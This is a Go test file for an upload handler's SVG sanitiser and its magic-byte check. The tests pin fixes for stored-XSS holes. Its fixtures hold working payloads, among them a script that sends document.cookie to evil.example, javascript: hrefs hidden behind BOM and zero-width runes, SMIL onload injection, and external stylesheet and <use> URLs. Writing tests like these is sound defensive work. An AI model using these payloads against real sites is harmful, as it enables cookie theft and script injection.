package uploads_test

// =============================================================================
// Bundle b10 "uploads-gated" — three residual sinks past the upload hardening.
//
//   #3279 — sanitizeSVG passed style="" / <style> CSS url(javascript:...) through
//           verbatim and re-emitted xml.ProcInst tokens (<?xml-stylesheet?>).
//   #3299 — isDangerousURIScheme missed Cf-category scheme-bypass runes, SMIL
//           attributeName=on* event handlers, url()-wrapped javascript: schemes,
//           and external <use href> references.
//   #3326 — handleUpload trusted the multipart Content-Type header without any
//           http.DetectContentType magic-byte verification, so HTML could be
//           stored as a .png object.
//
// Each test pins the security INVARIANT (the dangerous token must not reach the
// stored bytes / the spoofed upload must be rejected), not the exact sanitised
// output, so the sanitiser is free to evolve its emission as long as the sink
// stays closed.
// =============================================================================

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/uploads"
)

// -----------------------------------------------------------------------------
// #3279 — style url(javascript:) + <style> element + xml-stylesheet ProcInst
// -----------------------------------------------------------------------------

// TestSVGSanitization_StyleAttribute_JavascriptURLNeutralized pins #3279 sink 1
// (attribute form): a style="" attribute carrying a CSS url(javascript:...) sink
// must not survive into the stored bytes.
func TestSVGSanitization_StyleAttribute_JavascriptURLNeutralized(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<circle r="10" style="fill:url(javascript:alert(1))"/></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("style-attr url(javascript:): want 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#3279: style-attribute url(javascript:) survived sanitization; stored=%s", stored)
	}
}

// TestSVGSanitization_StyleElement_Dropped pins #3279 sink 1 (element form): a
// <style> element whose CSS carries a dangerous url() must be stripped whole so
// its text never reaches the stored bytes.
func TestSVGSanitization_StyleElement_Dropped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<style>circle{fill:url(javascript:alert(document.cookie))}</style>` +
		`<circle r="10"/></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("<style> element: want 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#3279: <style> CSS url(javascript:) survived sanitization; stored=%s", stored)
	}
	if strings.Contains(strings.ToLower(stored), "<style") {
		t.Errorf("#3279: <style> element survived sanitization; stored=%s", stored)
	}
	// Non-<style> siblings must be preserved — the strip is surgical.
	if !strings.Contains(stored, "circle") {
		t.Errorf("#3279: sibling <circle> lost when <style> was stripped; stored=%s", stored)
	}
}

// TestSVGSanitization_XmlStylesheetProcInst_Dropped pins #3279 sink 2: the
// <?xml-stylesheet href="http://attacker/evil.css"?> processing instruction must
// be dropped, not re-emitted verbatim (the mirrored gap of the #2905 Directive
// fix).
func TestSVGSanitization_XmlStylesheetProcInst_Dropped(t *testing.T) {
	svg := []byte(`<?xml-stylesheet type="text/css" href="http://attacker.example/evil.css"?>` +
		`<svg xmlns="http://www.w3.org/2000/svg"><circle r="10"/></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("xml-stylesheet PI: want 200; got %d", status)
	}
	if strings.Contains(stored, "xml-stylesheet") {
		t.Errorf("#3279: <?xml-stylesheet?> PI survived sanitization; stored=%s", stored)
	}
	if strings.Contains(stored, "attacker.example") {
		t.Errorf("#3279: external stylesheet href survived sanitization; stored=%s", stored)
	}
	if !strings.Contains(stored, "circle") {
		t.Errorf("#3279: <circle> lost when the leading PI was dropped; stored=%s", stored)
	}
}

// TestSVGSanitization_BenignStyleAttribute_Preserved is the green-path guard:
// a safe style="" attribute (no dangerous scheme) must NOT be dropped, so the
// #3279 fix does not neuter legitimate inline styling.
func TestSVGSanitization_BenignStyleAttribute_Preserved(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<circle r="10" style="fill:blue;stroke:red"/></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("benign style attr: want 200; got %d", status)
	}
	if !strings.Contains(stored, "fill:blue") {
		t.Errorf("#3279: benign style attribute was dropped; stored=%s", stored)
	}
}

// -----------------------------------------------------------------------------
// #3299 — Cf-rune href bypass, SMIL on* handler, url()-wrapped SMIL value, <use>
// -----------------------------------------------------------------------------

// TestSVGSanitization_BOMPrefixedJavascriptHref_Neutralized pins #3299 P1: a
// javascript: href prefixed by a U+FEFF BOM (a Cf-category rune browsers strip
// during URL normalisation, invisible to strings.TrimSpace) must be neutralised.
func TestSVGSanitization_BOMPrefixedJavascriptHref_Neutralized(t *testing.T) {
	// U+FEFF BOM immediately before the scheme.
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<a href="` + "\uFEFF" + `javascript:alert(document.cookie)"><text>x</text></a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("BOM-prefixed js href: want 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#3299 P1: BOM-prefixed javascript: href survived sanitization; stored=%s", stored)
	}
}

// TestSVGSanitization_ZeroWidthSpaceJavascriptHref_Neutralized covers a second
// Cf-category rune (U+200B ZWSP) to pin the general Cf-class fix, not a single
// BOM special-case.
func TestSVGSanitization_ZeroWidthSpaceJavascriptHref_Neutralized(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<a href="` + "\u200B" + `javascript:alert(1)"><text>x</text></a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("ZWSP-prefixed js href: want 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#3299 P1: ZWSP-prefixed javascript: href survived sanitization; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILOnEventHandler_Stripped pins #3299 P2: a SMIL
// <set>/<animate> whose attributeName targets an on* event handler writes that
// handler onto its target element at render time and must be stripped whole.
func TestSVGSanitization_SMILOnEventHandler_Stripped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<rect id="r"/>` +
		`<set attributeName="onload" to="alert(document.cookie)" targetElement="r"/>` +
		`</svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("SMIL onload: want 200; got %d", status)
	}
	if strings.Contains(strings.ToLower(stored), "onload") {
		t.Errorf("#3299 P2: SMIL attributeName=onload survived sanitization; stored=%s", stored)
	}
	if strings.Contains(stored, "alert(document.cookie)") {
		t.Errorf("#3299 P2: SMIL onload payload survived sanitization; stored=%s", stored)
	}
	// The target <rect> (not the SMIL element) must be preserved.
	if !strings.Contains(stored, "<rect") {
		t.Errorf("#3299 P2: target <rect> lost when the SMIL element was stripped; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILValuesCSSUrlJavascript_Neutralized pins #3299 P3a: a
// non-href SMIL animation whose values= wraps javascript: in a CSS url() must be
// neutralised — isDangerousURIScheme must unwrap url() before the prefix check.
func TestSVGSanitization_SMILValuesCSSUrlJavascript_Neutralized(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<rect id="r"/>` +
		`<animate attributeName="fill" values="url(javascript:alert(1))" begin="0s"/>` +
		`</svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("SMIL values=url(javascript:): want 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#3299 P3a: SMIL values=url(javascript:) survived sanitization; stored=%s", stored)
	}
}

// TestSVGSanitization_ExternalUseHref_Neutralized pins #3299 P3b: an external or
// protocol-relative <use href> pulls a remote SVG subtree into a same-origin
// render (script-execution / SSRF vector) and must be neutralised to "#".
func TestSVGSanitization_ExternalUseHref_Neutralized(t *testing.T) {
	cases := []struct {
		name string
		href string
		leak string
	}{
		{"https", "https://attacker.com/evil.svg#x", "attacker.com"},
		{"protocol_relative", "//attacker.com/evil.svg#x", "attacker.com"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
				`<use href="` + c.href + `"/></svg>`)
			stored, status := uploadSVGBody(t, svg)
			if status != http.StatusOK {
				t.Fatalf("external use href: want 200; got %d", status)
			}
			if strings.Contains(stored, c.leak) {
				t.Errorf("#3299 P3b: external <use href=%q> survived sanitization; stored=%s", c.href, stored)
			}
		})
	}
}

// TestSVGSanitization_LocalUseFragment_Preserved is the green-path guard: a
// same-document <use href="#id"> fragment reference is legitimate and common
// (icon sprites, gradient reuse) and must NOT be neutralised.
func TestSVGSanitization_LocalUseFragment_Preserved(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<defs><g id="icon"><circle r="5"/></g></defs>` +
		`<use href="#icon"/></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("local use fragment: want 200; got %d", status)
	}
	if !strings.Contains(stored, `href="#icon"`) {
		t.Errorf("#3299 P3b: local same-document <use href=\"#icon\"> was wrongly neutralised; stored=%s", stored)
	}
}

// -----------------------------------------------------------------------------
// #3326 — magic-byte verification against the declared Content-Type
// -----------------------------------------------------------------------------

// postUpload posts arbitrary bytes with a declared multipart Content-Type and
// returns the recorder plus the storage stub so the test can assert on both the
// HTTP status and whether anything was stored.
func postUpload(t *testing.T, declaredCT string, body []byte, opts uploads.Opts) (*httptest.ResponseRecorder, *stubStorage) {
	t.Helper()
	st := &stubStorage{}
	h := uploads.NewHandler(st, opts)
	ct, mp := buildMultipart(t, "image", "x.png", declaredCT, body)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", mp)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec, st
}

// TestHandler_RejectsHTMLBytesLabeledAsImage pins #3326: HTML bytes declared as
// image/png must be rejected (400) and never stored — http.DetectContentType
// sniffs them as text/html, a CDN/browser sniff-and-execute vector under a .png
// key.
func TestHandler_RejectsHTMLBytesLabeledAsImage(t *testing.T) {
	htmlBytes := []byte(`<html><script>fetch("//evil.example/"+document.cookie)</script></html>`)
	rec, st := postUpload(t, "image/png", htmlBytes, uploads.Opts{})

	if rec.Code != http.StatusBadRequest {
		t.Fatalf("#3326: HTML-as-image/png must be rejected; got %d body=%s", rec.Code, rec.Body.String())
	}
	if len(st.calls()) != 0 {
		t.Errorf("#3326: spoofed HTML bytes must NOT be stored; got %d storage calls", len(st.calls()))
	}
}

// TestHandler_RejectsHTMLFragmentLabeledAsImage covers a bare HTML fragment (no
// <html> wrapper) — http.DetectContentType still sniffs <div ...> as text/html.
func TestHandler_RejectsHTMLFragmentLabeledAsImage(t *testing.T) {
	rec, st := postUpload(t, "image/png", []byte(`<div onclick="steal()">click me</div>`), uploads.Opts{})
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("#3326: HTML fragment as image/png must be rejected; got %d body=%s", rec.Code, rec.Body.String())
	}
	if len(st.calls()) != 0 {
		t.Errorf("#3326: spoofed HTML fragment must NOT be stored; got %d storage calls", len(st.calls()))
	}
}

// TestHandler_AcceptsRealImageBytes is the green-path guard: real PNG magic
// bytes declared as image/png sniff as image/png and must still be accepted, so
// the #3326 check does not over-reject genuine uploads.
func TestHandler_AcceptsRealImageBytes(t *testing.T) {
	realPNG := []byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
	rec, st := postUpload(t, "image/png", realPNG, uploads.Opts{})
	if rec.Code != http.StatusOK {
		t.Fatalf("#3326: real PNG bytes must be accepted; got %d body=%s", rec.Code, rec.Body.String())
	}
	if len(st.calls()) != 1 {
		t.Errorf("#3326: real PNG must be stored exactly once; got %d storage calls", len(st.calls()))
	}
}

// TestHandler_AcceptsInertOpaqueBytes pins the design property that inert bytes
// (sniffed as text/plain, not an active-web type) are NOT rejected — the check
// targets only the exploitable active-content spoof, not every non-image byte
// stream, so opaque/placeholder payloads keep working.
func TestHandler_AcceptsInertOpaqueBytes(t *testing.T) {
	rec, st := postUpload(t, "image/png", []byte("not-html-just-opaque-bytes"), uploads.Opts{})
	if rec.Code != http.StatusOK {
		t.Fatalf("#3326: inert opaque bytes must be accepted; got %d body=%s", rec.Code, rec.Body.String())
	}
	if len(st.calls()) != 1 {
		t.Errorf("#3326: inert bytes must be stored; got %d storage calls", len(st.calls()))
	}
}

// TestHandler_SVGPathExemptFromMagicByteCheck pins that the SVG opt-in path is
// not caught by the magic-byte check (SVG is XML by nature; it is hardened
// structurally by sanitizeSVG instead). An XML-declared SVG that would sniff as
// text/xml must still be accepted.
func TestHandler_SVGPathExemptFromMagicByteCheck(t *testing.T) {
	svg := []byte(`<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><circle r="10"/></svg>`)
	rec, st := postUpload(t, "image/svg+xml", svg, uploads.Opts{AllowedContentTypes: []string{"image/svg+xml"}})
	if rec.Code != http.StatusOK {
		t.Fatalf("#3326: opted-in SVG must not be blocked by the magic-byte check; got %d body=%s", rec.Code, rec.Body.String())
	}
	if len(st.calls()) != 1 {
		t.Errorf("#3326: opted-in SVG must be stored; got %d storage calls", len(st.calls()))
	}
}
